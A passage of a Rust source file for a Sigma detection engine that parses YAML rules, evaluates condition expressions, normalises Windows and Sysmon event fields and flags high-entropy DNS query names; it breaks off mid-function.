//! Live Community Sigma YAML Detection Engine (Pure Rust v5.0).
//!
//! Embeds the 20 core tracebox Sigma rules (`tracebox_core_sigma.yml`) via `include_str!`
//! and parses multi-document YAML with `serde_yaml_ng::Deserializer::from_str`.
//! Compiles field matchers (`|contains`, `|contains|all`, `|startswith`, `|endswith`, `|re`,
//! `|all`, `|cased`, wildcards `*`/`?`) and safe recursive-descent boolean condition ASTs
//! (`and`, `or`, `not`, parentheses, `1 of <pattern>`, `all of <pattern>`, `1 of them`,
//! `all of them`, `selection and not filter*`) with zero `eval`.

use std::collections::{HashMap, HashSet, VecDeque};
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::Mutex;

use regex::{Regex, RegexBuilder};
use serde::Deserialize;
use serde_json::{Map, Value as JsonValue};
use serde_yaml_ng::{Deserializer as YamlDeserializer, Value as YamlValue};
use sha2::{Digest, Sha256};

use crate::engine::types::{utc_now_iso, SigmaHit, SigmaRuleSummary, SigmaStatus};

/// Embedded 20 core tracebox Sigma rules (always armed standalone).
pub const DEFAULT_SIGMA_RULES: &str = include_str!("../../../rules/sigma/tracebox_core_sigma.yml");

const MAX_SEEN_HITS: usize = 50_000;
const MAX_RECENT_HITS: usize = 100;

fn level_to_severity(level: &str) -> &'static str {
    match level {
        "critical" => "CRITICAL",
        "high" => "HIGH",
        "medium" => "MEDIUM",
        "low" => "LOW",
        "informational" | "info" => "INFO",
        _ => "MEDIUM",
    }
}

fn extract_basename(path: &str) -> String {
    let clean = path.trim();
    if clean.is_empty() {
        return String::new();
    }
    clean
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or(clean)
        .to_string()
}

fn shannon_entropy(s: &str) -> f64 {
    if s.is_empty() {
        return 0.0;
    }
    let mut counts = [0usize; 256];
    let bytes = s.as_bytes();
    for &b in bytes {
        counts[b as usize] += 1;
    }
    let len = bytes.len() as f64;
    let mut ent = 0.0;
    for &c in &counts {
        if c > 0 {
            let p = (c as f64) / len;
            ent -= p * p.log2();
        }
    }
    ent
}

fn dns_high_entropy(query_name: &str) -> bool {
    let clean = query_name.trim().to_ascii_lowercase();
    let clean = clean.trim_end_matches('.');
    let labels: Vec<&str> = clean.split('.').filter(|l| !l.is_empty()).collect();
    if labels.is_empty() {
        return false;
    }
    let candidates = if labels.len() >= 3 {
        &labels[..labels.len() - 2]
    } else {
        &labels[..1]
    };
    let best = candidates
        .iter()
        .copied()
        .max_by(|a, b| {
            shannon_entropy(a)
                .partial_cmp(&shannon_entropy(b))
                .unwrap_or(std::cmp::Ordering::Equal)
                .then_with(|| a.len().cmp(&b.len()))
        })
        .unwrap_or("");
    best.len() >= 12 && shannon_entropy(best) >= 3.8
}

/// Allocation-free wildcard glob match (`*` = any sequence, `?` = any single char).
fn glob_match(pattern: &str, text: &str) -> bool {
    let p: Vec<char> = pattern.chars().collect();
    let t: Vec<char> = text.chars().collect();
    let (mut pi, mut ti) = (0usize, 0usize);
    let mut star_idx: Option<usize> = None;
    let mut match_idx: usize = 0;

    while ti < t.len() {
        if pi < p.len() && (p[pi] == '?' || p[pi] == t[ti]) {
            pi += 1;
            ti += 1;
        } else if pi < p.len() && p[pi] == '*' {
            star_idx = Some(pi);
            match_idx = ti;
            pi += 1;
        } else if let Some(si) = star_idx {
            pi = si + 1;
            match_idx += 1;
            ti = match_idx;
        } else {
            return false;
        }
    }

    while pi < p.len() && p[pi] == '*' {
        pi += 1;
    }
    pi == p.len()
}

fn sha256_hex(input: &str) -> String {
    let mut hasher = Sha256::new();
    hasher.update(input.as_bytes());
    hex::encode(hasher.finalize())
}

// ============================================================================
// Safe Recursive-Descent Sigma Condition Parser & AST Evaluator
// ============================================================================

#[derive(Debug, Clone)]
enum CondNode {
    Ident(String),
    Quant { all: bool, pattern: String },
    Not(Box<CondNode>),
    And(Box<CondNode>, Box<CondNode>),
    Or(Box<CondNode>, Box<CondNode>),
}

impl CondNode {
    fn eval(&self, results: &HashMap<String, bool>) -> bool {
        match self {
            CondNode::Ident(name) => {
                if name.contains('*') || name.contains('?') {
                    let pat_l = name.to_ascii_lowercase();
                    results
                        .iter()
                        .filter(|(k, _)| glob_match(&pat_l, &k.to_ascii_lowercase()))
                        .any(|(_, &v)| v)
                } else {
                    results.get(name).copied().unwrap_or(false)
                }
            }
            CondNode::Quant { all, pattern } => {
                let pat_l = pattern.to_ascii_lowercase();
                let mut matched_vals: Vec<bool> = if pat_l == "them" {
                    let non_filters: Vec<bool> = results
                        .iter()
                        .filter(|(k, _)| !k.to_ascii_lowercase().starts_with("filter"))
                        .map(|(_, &v)| v)
                        .collect();
                    if non_filters.is_empty() {
                        results.values().copied().collect()
                    } else {
                        non_filters
                    }
                } else {
                    results
                        .iter()
                        .filter(|(k, _)| glob_match(&pat_l, &k.to_ascii_lowercase()))
                        .map(|(_, &v)| v)
                        .collect()
                };

                if matched_vals.is_empty() {
                    return false;
                }
                if *all {
                    matched_vals.drain(..).all(|v| v)
                } else {
                    matched_vals.drain(..).any(|v| v)
                }
            }
            CondNode::Not(child) => !child.eval(results),
            CondNode::And(lhs, rhs) => lhs.eval(results) && rhs.eval(results),
            CondNode::Or(lhs, rhs) => lhs.eval(results) || rhs.eval(results),
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum Token {
    LParen,
    RParen,
    And,
    Or,
    Not,
    Quant { all: bool, pattern: String },
    Ident(String),
}

fn tokenize_condition(expr: &str) -> Result<Vec<Token>, String> {
    let trimmed = expr.trim();
    if trimmed.is_empty() {
        return Err("Sigma detection.condition is empty".to_string());
    }

    let chars: Vec<char> = trimmed.chars().collect();
    let mut raw_words: Vec<String> = Vec::new();
    let mut i = 0usize;
    while i < chars.len() {
        let ch = chars[i];
        if ch.is_whitespace() {
            i += 1;
            continue;
        }
        if ch == '(' {
            raw_words.push("(".to_string());
            i += 1;
            continue;
        }
        if ch == ')' {
            raw_words.push(")".to_string());
            i += 1;
            continue;
        }
        if ch.is_ascii_alphanumeric() || matches!(ch, '_' | '-' | '*' | '?') {
            let start = i;
            while i < chars.len()
                && (chars[i].is_ascii_alphanumeric()
                    || matches!(chars[i], '_' | '-' | '*' | '?'))
            {
                i += 1;
            }
            raw_words.push(chars[start..i].iter().collect());
            continue;
        }
        return Err(format!(
            "Invalid Sigma condition syntax near '{}'",
            chars[i..chars.len().min(i + 20)].iter().collect::<String>()
        ));
    }

    if raw_words.is_empty() {
        return Err("Sigma detection.condition contains no tokens".to_string());
    }

    let mut tokens = Vec::with_capacity(raw_words.len());
    let mut idx = 0usize;
    while idx < raw_words.len() {
        let w = &raw_words[idx];
        let wl = w.to_ascii_lowercase();
        if w == "(" {
            tokens.push(Token::LParen);
            idx += 1;
        } else if w == ")" {
            tokens.push(Token::RParen);
            idx += 1;
        } else if (wl == "1" || wl == "all")
            && idx + 2 < raw_words.len()
            && raw_words[idx + 1].eq_ignore_ascii_case("of")
        {
            let pat = raw_words[idx + 2].clone();
            if pat == "(" || pat == ")" {
                return Err(format!("Invalid quantifier target '{pat}' in '{expr}'"));
            }
            tokens.push(Token::Quant {
                all: wl == "all",
                pattern: pat,
            });
            idx += 3;
        } else if wl == "and" {
            tokens.push(Token::And);
            idx += 1;
        } else if wl == "or" {
            tokens.push(Token::Or);
            idx += 1;
        } else if wl == "not" {
            tokens.push(Token::Not);
            idx += 1;
        } else {
            tokens.push(Token::Ident(w.clone()));
            idx += 1;
        }
    }

    Ok(tokens)
}

struct ConditionParser<'a> {
    expr: &'a str,
    tokens: Vec<Token>,
    pos: usize,
    known: &'a HashSet<String>,
}

impl<'a> ConditionParser<'a> {
    fn parse(expr: &'a str, known: &'a HashSet<String>) -> Result<CondNode, String> {
        let tokens = tokenize_condition(expr)?;
        let mut parser = Self {
            expr,
            tokens,
            pos: 0,
            known,
        };
        let node = parser.parse_or()?;
        if let Some(tok) = parser.peek() {
            return Err(format!(
                "Unexpected trailing token {:?} in Sigma condition '{}'",
                tok, parser.expr
            ));
        }
        Ok(node)
    }

    fn peek(&self) -> Option<&Token> {
        self.tokens.get(self.pos)
    }

    fn next(&mut self) -> Option<Token> {
        if self.pos < self.tokens.len() {
            let tok = self.tokens[self.pos].clone();
            self.pos += 1;
            Some(tok)
        } else {
            None
        }
    }

    fn parse_or(&mut self) -> Result<CondNode, String> {
        let mut left = self.parse_and()?;
        while matches!(self.peek(), Some(Token::Or)) {
            self.next();
            let right = self.parse_and()?;
            left = CondNode::Or(Box::new(left), Box::new(right));
        }
        Ok(left)
    }

    fn parse_and(&mut self) -> Result<CondNode, String> {
        let mut left = self.parse_not()?;
        while matches!(self.peek(), Some(Token::And)) {
            self.next();
            let right = self.parse_not()?;
            left = CondNode::And(Box::new(left), Box::new(right));
        }
        Ok(left)
    }

    fn parse_not(&mut self) -> Result<CondNode, String> {
        if matches!(self.peek(), Some(Token::Not)) {
            self.next();
            let child = self.parse_not()?;
            return Ok(CondNode::Not(Box::new(child)));
        }
        self.parse_primary()
    }

    fn parse_primary(&mut self) -> Result<CondNode, String> {
        let tok = self
            .next()
            .ok_or_else(|| format!("Unexpected end of Sigma condition '{}'", self.expr))?;
        match tok {
            Token::LParen => {
                let node = self.parse_or()?;
                match self.next() {
                    Some(Token::RParen) => Ok(node),
                    other => Err(format!(
                        "Expected ')' in Sigma condition '{}', got {:?}",
                        self.expr, other
                    )),
                }
            }
            Token::Quant { all, pattern } => Ok(CondNode::Quant { all, pattern }),
            Token::Ident(ident) => {
                if !ident.contains('*') && !ident.contains('?') && !self.known.contains(&ident) {
                    return Err(format!(
                        "Unknown selection identifier '{}' in Sigma condition '{}'",
                        ident, self.expr
                    ));
                }
                Ok(CondNode::Ident(ident))
            }
            other => Err(format!(
                "Unexpected token {:?} in Sigma condition '{}'",
                other, self.expr
            )),
        }
    }
}

// ============================================================================
// Compiled Field Matchers & Sigma Rule Structures
// ============================================================================

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum MatchOp {
    Exact,
    Contains,
    StartsWith,
    EndsWith,
    Regex,
}

#[derive(Debug, Clone)]
enum CompiledPattern {
    Null,
    Text(String),
    Regex(Regex),
}

#[derive(Debug, Clone)]
struct CompiledFieldMatcher {
    field_lower: String,
    op: MatchOp,
    require_all: bool,
    cased: bool,
    patterns: Vec<CompiledPattern>,
}

impl CompiledFieldMatcher {
    fn eval(&self, norm_event: &HashMap<String, String>) -> bool {
        let Some(val) = norm_event.get(&self.field_lower) else {
            return if self.require_all {
                self.patterns
                    .iter()
                    .all(|p| matches!(p, CompiledPattern::Null))
            } else {
                self.patterns
                    .iter()
                    .any(|p| matches!(p, CompiledPattern::Null))
            };
        };

        let check = |pat: &CompiledPattern| -> bool {
            match pat {
                CompiledPattern::Null => val.is_empty(),
                CompiledPattern::Regex(re) => re.is_match(val),
                CompiledPattern::Text(p) => {
                    let cand_owned;
                    let cand: &str = if self.cased {
                        val.as_str()
                    } else {
                        cand_owned = val.to_ascii_lowercase();
                        cand_owned.as_str()
                    };
                    match self.op {
                        MatchOp::Contains => cand.contains(p.as_str()),
                        MatchOp::StartsWith => cand.starts_with(p.as_str()),
                        MatchOp::EndsWith => cand.ends_with(p.as_str()),
                        MatchOp::Exact => {
                            if p.contains('*') || p.contains('?') {
                                glob_match(p.as_str(), cand)
                            } else {
                                cand == p.as_str()
                            }
                        }
                        MatchOp::Regex => false,
                    }
                }
            }
        };

        if self.require_all {
            self.patterns.iter().all(check)
        } else {
            self.patterns.iter().any(check)
        }
    }
}

#[derive(Debug, Clone)]
enum CompiledSelection {
    FieldMap(Vec<CompiledFieldMatcher>),
    ListOfMaps(Vec<Vec<CompiledFieldMatcher>>),
    Keywords(Vec<String>),
}

impl CompiledSelection {
    fn eval(&self, norm_event: &HashMap<String, String>, full_text_lower: &str) -> bool {
        match self {
            CompiledSelection::FieldMap(matchers) => matchers.iter().all(|m| m.eval(norm_event)),
            CompiledSelection::ListOfMaps(groups) => groups
                .iter()
                .any(|grp| grp.iter().all(|m| m.eval(norm_event))),
            CompiledSelection::Keywords(kws) => {
                kws.iter().any(|kw| full_text_lower.contains(kw.as_str()))
            }
        }
    }
}

fn yaml_scalar_to_string(v: &YamlValue) -> Option<String> {
    match v {
        YamlValue::Null => None,
        YamlValue::Bool(b) => Some(if *b { "true" } else { "false" }.to_string()),
        YamlValue::Number(n) => Some(n.to_string()),
        YamlValue::String(s) => Some(s.clone()),
        YamlValue::Tagged(t) => yaml_scalar_to_string(&t.value),
        _ => None,
    }
}

fn compile_field_spec(raw_key: &str, raw_val: &YamlValue) -> Result<CompiledFieldMatcher, String> {
    let parts: Vec<&str> = raw_key
        .split('|')
        .map(|s| s.trim())
        .filter(|s| !s.is_empty())
        .collect();
    if parts.is_empty() {
        return Err(format!("Invalid empty Sigma field key: '{raw_key}'"));
    }

    let field_lower = parts[0].to_ascii_lowercase();
    let mut op = MatchOp::Exact;
    let mut require_all = false;
    let mut cased = false;

    for mod_raw in &parts[1..] {
        match mod_raw.to_ascii_lowercase().as_str() {
            "contains" => op = MatchOp::Contains,
            "startswith" => op = MatchOp::StartsWith,
            "endswith" => op = MatchOp::EndsWith,
            "re" => op = MatchOp::Regex,
            "all" => require_all = true,
            "cased" => cased = true,
            "windash" | "base64" | "base64offset" => {}
            other => {
                return Err(format!(
                    "Unsupported Sigma field modifier '|{other}' in '{raw_key}'"
                ));
            }
        }
    }

    let items: Vec<&YamlValue> = match raw_val {
        YamlValue::Sequence(seq) => seq.iter().collect(),
        other => vec![other],
    };

    let mut patterns = Vec::with_capacity(items.len());
    for item in items {
        if item.is_null() {
            patterns.push(CompiledPattern::Null);
            continue;
        }
        let s = yaml_scalar_to_string(item)
            .ok_or_else(|| format!("Non-scalar value in Sigma field '{raw_key}'"))?;
        if op == MatchOp::Regex {
            let re = RegexBuilder::new(&s)
                .case_insensitive(!cased)
                .build()
                .map_err(|e| format!("Invalid regex in Sigma field '{raw_key}': {e}"))?;
            patterns.push(CompiledPattern::Regex(re));
        } else {
            let stored = if cased { s } else { s.to_ascii_lowercase() };
            patterns.push(CompiledPattern::Text(stored));
        }
    }

    Ok(CompiledFieldMatcher {
        field_lower,
        op,
        require_all,
        cased,
        patterns,
    })
}

fn compile_mapping_matchers(
    map: &serde_yaml_ng::Mapping,
) -> Result<Vec<CompiledFieldMatcher>, String> {
    let mut matchers = Vec::with_capacity(map.len());
    for (k, v) in map {
        let key_str = yaml_scalar_to_string(k)
            .ok_or_else(|| "Sigma selection field key must be a string".to_string())?;
        matchers.push(compile_field_spec(&key_str, v)?);
    }
    Ok(matchers)
}

fn compile_selection_block(raw_block: &YamlValue) -> Result<CompiledSelection, String> {
    match raw_block {
        YamlValue::Mapping(map) => Ok(CompiledSelection::FieldMap(compile_mapping_matchers(map)?)),
        YamlValue::Sequence(seq) => {
            if !seq.is_empty() && seq.iter().all(|v| matches!(v, YamlValue::Mapping(_))) {
                let mut groups = Vec::with_capacity(seq.len());
                for item in seq {
                    if let YamlValue::Mapping(m) = item {
                        groups.push(compile_mapping_matchers(m)?);
                    }
                }
                Ok(CompiledSelection::ListOfMaps(groups))
            } else {
                let keywords: Vec<String> = seq
                    .iter()
                    .filter_map(yaml_scalar_to_string)
                    .map(|s| s.to_ascii_lowercase())
                    .collect();
                Ok(CompiledSelection::Keywords(keywords))
            }
        }
        _ => Err("Unsupported Sigma selection block type".to_string()),
    }
}

fn extract_mitre_tags(tags_val: Option<&YamlValue>) -> Vec<String> {
    let Some(YamlValue::Sequence(seq)) = tags_val else {
        return Vec::new();
    };
    let mut found: HashSet<String> = HashSet::new();
    for item in seq {
        if let Some(tag) = yaml_scalar_to_string(item) {
            let t = tag.trim().to_ascii_lowercase();
            if let Some(rest) = t.strip_prefix("attack.") {
                if is_mitre_technique_id(rest) {
                    found.insert(rest.to_ascii_uppercase());
                }
            }
        }
    }
    let mut sorted: Vec<String> = found.into_iter().collect();
    sorted.sort();
    sorted
}

fn is_mitre_technique_id(s: &str) -> bool {
    let bytes = s.as_bytes();
    if bytes.len() == 5 {
        bytes[0] == b't' && bytes[1..5].iter().all(|b| b.is_ascii_digit())
    } else if bytes.len() == 9 {
        bytes[0] == b't'
            && bytes[1..5].iter().all(|b| b.is_ascii_digit())
            && bytes[5] == b'.'
            && bytes[6..9].iter().all(|b| b.is_ascii_digit())
    } else {
        false
    }
}

fn yaml_to_json(v: &YamlValue) -> JsonValue {
    match v {
        YamlValue::Null => JsonValue::Null,
        YamlValue::Bool(b) => JsonValue::Bool(*b),
        YamlValue::Number(n) => {
            if let Some(i) = n.as_i64() {
                JsonValue::from(i)
            } else if let Some(u) = n.as_u64() {
                JsonValue::from(u)
            } else if let Some(f) = n.as_f64() {
                serde_json::Number::from_f64(f)
                    .map(JsonValue::Number)
                    .unwrap_or(JsonValue::Null)
            } else {
                JsonValue::String(n.to_string())
            }
        }
        YamlValue::String(s) => JsonValue::String(s.clone()),
        YamlValue::Sequence(seq) => JsonValue::Array(seq.iter().map(yaml_to_json).collect()),
        YamlValue::Mapping(map) => {
            let mut obj = Map::new();
            for (k, val) in map {
                if let Some(ks) = yaml_scalar_to_string(k) {
                    obj.insert(ks, yaml_to_json(val));
                }
            }
            JsonValue::Object(obj)
        }
        YamlValue::Tagged(t) => yaml_to_json(&t.value),
    }
}

#[derive(Debug, Clone)]
struct CompiledSigmaRule {
    id: String,
    title: String,
    level: String,
    description: String,
    logsource: HashMap<String, String>,
    logsource_json: JsonValue,
    mitre: Vec<String>,
    selections: HashMap<String, CompiledSelection>,
    condition_ast: CondNode,
    raw_yaml: YamlValue,
    enabled: bool,
    hits: u64,
    rule_status: String,
}

impl CompiledSigmaRule {
    fn to_summary(&self) -> SigmaRuleSummary {
        SigmaRuleSummary {
            id: self.id.clone(),
            title: self.title.clone(),
            level: self.level.clone(),
            logsource: self.logsource_json.clone(),
            mitre: self.mitre.clone(),
            hits: self.hits,
            enabled: self.enabled,
            description: self.description.clone(),
            status: if self.enabled {
                self.rule_status.clone()
            } else {
                "disabled".to_string()
            },
        }
    }
}

fn compile_sigma_doc(doc: &YamlValue) -> Result<CompiledSigmaRule, String> {
    let map = doc
        .as_mapping()
        .ok_or_else(|| "Sigma rule document must be a YAML mapping".to_string())?;

    let get_str = |key: &str| -> String {
        map.get(YamlValue::String(key.to_string()))
            .and_then(yaml_scalar_to_string)
            .map(|s| s.trim().to_string())
            .unwrap_or_default()
    };

    let title = get_str("title");
    if title.is_empty() {
        return Err("Sigma rule is missing required 'title' field".to_string());
    }

    let detection_val = map
        .get(YamlValue::String("detection".to_string()))
        .and_then(|v| v.as_mapping())
        .ok_or_else(|| format!("Sigma rule '{title}' is missing required 'detection' mapping"))?;

    let condition_str = detection_val
        .get(YamlValue::String("condition".to_string()))
        .and_then(yaml_scalar_to_string)
        .map(|s| s.trim().to_string())
        .unwrap_or_default();
    if condition_str.is_empty() {
        return Err(format!(
            "Sigma rule '{title}' is missing required 'detection.condition'"
        ));
    }

    let mut rule_id = get_str("id");
    if rule_id.is_empty() {
        let slug: String = title
            .to_ascii_lowercase()
            .chars()
            .map(|c| if c.is_ascii_alphanumeric() { c } else { '-' })
            .collect();
        let slug = slug.trim_matches('-');
        let slug = if slug.is_empty() {
            "rule"
        } else if slug.len() > 28 {
            &slug[..28]
        } else {
            slug
        };
        let short_hash = &sha256_hex(&format!("{title}|{condition_str}"))[..8];
        rule_id = format!("custom-{slug}-{short_hash}");
    }

    let level_raw = get_str("level").to_ascii_lowercase();
    let level = match level_raw.as_str() {
        "critical" | "high" | "medium" | "low" | "informational" | "info" => level_raw,
        _ => "medium".to_string(),
    };

    let rule_status = {
        let st = get_str("status");
        if st.is_empty() {
            "stable".to_string()
        } else {
            st
        }
    };

    let mut logsource = HashMap::new();
    let logsource_json = if let Some(ls_val) = map.get(YamlValue::String("logsource".to_string())) {
        if let Some(ls_map) = ls_val.as_mapping() {
            for (k, v) in ls_map {
                if let (Some(ks), Some(vs)) = (yaml_scalar_to_string(k), yaml_scalar_to_string(v)) {
                    logsource.insert(ks.to_ascii_lowercase(), vs);
                }
            }
            yaml_to_json(ls_val)
        } else {
            logsource.insert("product".to_string(), "windows".to_string());
            serde_json::json!({ "product": "windows" })
        }
    } else {
        logsource.insert("product".to_string(), "windows".to_string());
        serde_json::json!({ "product": "windows" })
    };

    let mut selections = HashMap::new();
    for (k, v) in detection_val {
        let Some(k_str) = yaml_scalar_to_string(k) else {
            continue;
        };
        if k_str.eq_ignore_ascii_case("condition") || k_str.eq_ignore_ascii_case("timeframe") {
            continue;
        }
        selections.insert(k_str, compile_selection_block(v)?);
    }

    if selections.is_empty() {
        return Err(format!(
            "Sigma rule '{title}' defines no detection selections"
        ));
    }

    let known_keys: HashSet<String> = selections.keys().cloned().collect();
    let condition_ast = ConditionParser::parse(&condition_str, &known_keys)?;
    let mitre = extract_mitre_tags(map.get(YamlValue::String("tags".to_string())));

    Ok(CompiledSigmaRule {
        id: rule_id,
        title,
        level,
        description: get_str("description"),
        logsource,
        logsource_json,
        mitre,
        selections,
        condition_ast,
        raw_yaml: doc.clone(),
        enabled: true,
        hits: 0,
        rule_status,
    })
}

// ============================================================================
// Event Normalization & Logsource Routing
// ============================================================================

fn json_scalar_to_string(v: &JsonValue) -> Option<String> {
    match v {
        JsonValue::Null => None,
        JsonValue::Bool(b) => Some(if *b { "true" } else { "false" }.to_string()),
        JsonValue::Number(n) => Some(n.to_string()),
        JsonValue::String(s) => Some(s.clone()),
        _ => None,
    }
}

fn first_non_empty(obj: &Map<String, JsonValue>, keys: &[&str]) -> String {
    for &k in keys {
        if let Some(val) = obj.get(k).and_then(json_scalar_to_string) {
            let trimmed = val.trim();
            if !trimmed.is_empty() {
                return trimmed.to_string();
            }
        }
    }
    String::new()
}

fn normalize_event_fields(
    obj: &Map<String, JsonValue>,
    source_type: &str,
) -> (HashMap<String, String>, String) {
    let src_l = source_type.trim().to_ascii_lowercase();
    let mut fields: HashMap<String, String> = HashMap::new();

    // Preserve all native scalar keys case-insensitively
    for (k, v) in obj {
        if let Some(s) = json_scalar_to_string(v) {
            fields.insert(k.to_ascii_lowercase(), s);
        }
    }

    let eid = first_non_empty(obj, &["event_id", "EventID", "EventId"]);
    if !eid.is_empty() {
        fields.insert("eventid".to_string(), eid);
    } else if src_l == "process" || src_l == "processes" {
        fields.insert("eventid".to_string(), "1".to_string());
    }

    let mut image = first_non_empty(obj, &["image", "Image", "exe"]);
    if image.is_empty() {
        let pname = first_non_empty(obj, &["process_name", "ProcessName"]);
        if pname.contains('\\') || pname.contains('/') {
            image = pname;
        }
    }

    let proc_name = {
        let raw = first_non_empty(obj, &["process_name", "ProcessName", "name"]);
        if !raw.is_empty() {
            raw
        } else {
            extract_basename(&image)
        }
    };

    if image.is_empty() && !proc_name.is_empty() {
        image = if proc_name.contains('\\') {
            proc_name.clone()
        } else {
            format!("\\{proc_name}")
        };
    }

    if !image.is_empty() {
        fields.insert("image".to_string(), image.clone());
        fields
            .entry("processname".to_string())
            .or_insert_with(|| image.clone());
    }
    if !proc_name.is_empty() {
        fields.insert("originalfilename".to_string(), extract_basename(&proc_name));
        fields
            .entry("processname".to_string())
            .or_insert_with(|| proc_name.clone());
    }

    let mut parent_image = first_non_empty(obj, &["parent_image", "ParentImage", "parent_name"]);
    if !parent_image.is_empty() && !parent_image.contains('\\') {
        parent_image = format!("\\{parent_image}");
    }
    if !parent_image.is_empty() {
        fields.insert("parentimage".to_string(), parent_image);
    }

    let cmdline = first_non_empty(obj, &["command_line", "CommandLine", "cmdline"]);
    if !cmdline.is_empty() {
        fields.insert("commandline".to_string(), cmdline.clone());
    }

    let msg = first_non_empty(obj, &["message", "Message"]);
    if !msg.is_empty() {
        fields.insert("message".to_string(), msg.clone());
        fields
            .entry("scriptblocktext".to_string())
            .or_insert_with(|| msg.clone());
        if matches!(src_l.as_str(), "powershell" | "eventlog")
            && !fields.contains_key("commandline")
        {
            fields.insert("commandline".to_string(), msg);
        }
    }

    let explicit_sb = first_non_empty(obj, &["ScriptBlockText", "script_block_text"]);
    if !explicit_sb.is_empty() {
        fields.insert("scriptblocktext".to_string(), explicit_sb);
    } else if !fields.contains_key("scriptblocktext") && !cmdline.is_empty() {
        fields.insert("scriptblocktext".to_string(), cmdline);
    }

    let target_file = first_non_empty(
        obj,
        &[
            "target_filename",
            "TargetFilename",
            "object_name",
            "ObjectName",
            "path",
        ],
    );
    if !target_file.is_empty() {
        fields
            .entry("targetfilename".to_string())
            .or_insert_with(|| target_file.clone());
        fields
            .entry("objectname".to_string())
            .or_insert_with(|| target_file);
    }

    let access_list = first_non_empty(obj, &["AccessList", "access_list", "accesses", "access_mask"]);
    if !access_list.is_empty() {
        fields.insert("accesslist".to_string(), access_list);
    }

    let sig_status = first_non_empty(obj, &["SignatureStatus", "signature_status"]);
    if !sig_status.is_empty() {
        fields.insert("signaturestatus".to_string(), sig_status);
    }

    let dest_ip = first_non_empty(
        obj,
        &[
            "destination_ip",
            "DestinationIp",
            "remote_ip",
            "source_ip",
            "IpAddress",
        ],
    );
    if !dest_ip.is_empty() {
        fields
            .entry("destinationip".to_string())
            .or_insert_with(|| dest_ip.clone());
        fields.entry("ipaddress".to_string()).or_insert(dest_ip);
    }

    let dest_port = first_non_empty(obj, &["destination_port", "DestinationPort"]);
    if !dest_port.is_empty() {
        fields.insert("destinationport".to_string(), dest_port);
    }

    let query_name = first_non_empty(obj, &["query_name", "QueryName", "domain", "entry"])
        .trim_end_matches('.')
        .to_string();
    if !query_name.is_empty() {
        let high_ent = dns_high_entropy(&query_name);
        fields.insert("queryname".to_string(), query_name);
        fields.insert(
            "dnshighentropy".to_string(),
            if high_ent { "true" } else { "false" }.to_string(),
        );
    } else {
        fields
            .entry("dnshighentropy".to_string())
            .or_insert_with(|| "false".to_string());
    }

    let user = first_non_empty(obj, &["user", "User", "username"]);
    if !user.is_empty() {
        fields.insert("user".to_string(), user.clone());
        fields.entry("subjectusername".to_string()).or_insert(user);
    }

    let pid = first_non_empty(obj, &["pid", "ProcessId"]);
    if !pid.is_empty() {
        fields.insert("processid".to_string(), pid);
    }

    let ppid = first_non_empty(obj, &["parent_pid", "ppid", "ParentProcessId"]);
    if !ppid.is_empty() {
        fields.insert("parentprocessid".to_string(), ppid);
    }

    let hashes = first_non_empty(obj, &["hashes", "Hashes", "sha256"]);
    if !hashes.is_empty() {
        fields.insert("hashes".to_string(), hashes);
    }

    let full_text_lower = fields
        .values()
        .filter(|v| !v.is_empty())
        .map(|v| v.to_ascii_lowercase())
        .collect::<Vec<_>>()
        .join(" ");

    (fields, full_text_lower)
}

fn logsource_matches(
    rule: &CompiledSigmaRule,
    source_type: &str,
    norm_event: &HashMap<String, String>,
) -> bool {
    let category = rule
        .logsource
        .get("category")
        .map(|s| s.trim().to_ascii_lowercase())
        .unwrap_or_default();
    let service = rule
        .logsource
        .get("service")
        .map(|s| s.trim().to_ascii_lowercase())
        .unwrap_or_default();
    let src_l = source_type.trim().to_ascii_lowercase();
    let eid_str = norm_event.get("eventid").map(|s| s.as_str()).unwrap_or("");
    let ev_source = norm_event
        .get("source")
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_default();

    if category.is_empty() && service.is_empty() {
        return true;
    }

    match category.as_str() {
        "process_creation" => {
            if matches!(src_l.as_str(), "process" | "processes") {
                return true;
            }
            if src_l == "sysmon" {
                return matches!(eid_str, "" | "1");
            }
            if matches!(src_l.as_str(), "security" | "eventlog") {
                return matches!(eid_str, "1" | "4688");
            }
            return norm_event.contains_key("image") || norm_event.contains_key("commandline");
        }
        "file_event" => {
            if src_l == "sysmon" {
                return eid_str == "11";
            }
            return eid_str == "11" || norm_event.contains_key("targetfilename");
        }
        "dns_query" => {
            if src_l == "sysmon" {
                return eid_str == "22";
            }
            if src_l == "dns" {
                return true;
            }
            return eid_str == "22" || norm_event.contains_key("queryname");
        }
        "network_connection" => {
            if src_l == "sysmon" {
                return eid_str == "3";
            }
            return eid_str == "3" || norm_event.contains_key("destinationip");
        }
        "ps_script" | "powershell" | "ps_classic_start" => {
            if matches!(src_l.as_str(), "powershell" | "eventlog") {
                return true;
            }
            if matches!(src_l.as_str(), "sysmon" | "process" | "processes") {
                return matches!(eid_str, "" | "1" | "4103" | "4104" | "400");
            }
            return norm_event.contains_key("scriptblocktext")
                || norm_event.contains_key("commandline");
        }
        _ => {}
    }

    match service.as_str() {
        "security" => {
            if matches!(src_l.as_str(), "security" | "sacl") {
                return true;
            }
            let is_sec_eid = matches!(
                eid_str,
                "4625" | "4663" | "4688" | "4698" | "4720" | "4732" | "1102"
            );
            if src_l == "eventlog" {
                return ev_source == "security" || is_sec_eid;
            }
            return is_sec_eid;
        }
        "windefend" | "defender" => return src_l == "defender" || ev_source == "defender",
        "system" => return src_l == "system" || ev_source == "system",
        "sysmon" => return src_l == "sysmon",
        _ => {}
    }

    true
}

fn event_dedup_id(obj: &Map<String, JsonValue>, source_type: &str) -> String {
    let explicit = first_non_empty(obj, &["id"]);
    if !explicit.is_empty() {
        return explicit;
    }
    let keys = [
        "event_id",
        "EventID",
        "record_id",
        "timestamp",
        "pid",
        "image",
        "Image",
        "process_name",
        "command_line",
        "CommandLine",
        "cmdline",
        "target_filename",
        "TargetFilename",
        "object_name",
        "ObjectName",
        "query_name",
        "QueryName",
        "destination_ip",
        "message",
    ];
    let fp = keys
        .iter()
        .map(|k| {
            obj.get(*k)
                .and_then(json_scalar_to_string)
                .unwrap_or_default()
        })
        .collect::<Vec<_>>()
        .join("|");
    let digest = &sha256_hex(&format!("{source_type}|{fp}"))[..16];
    format!("{source_type}_{digest}")
}

fn extract_u32_field(obj: &Map<String, JsonValue>, keys: &[&str]) -> Option<u32> {
    for &k in keys {
        if let Some(v) = obj.get(k) {
            if let Some(u) = v.as_u64() {
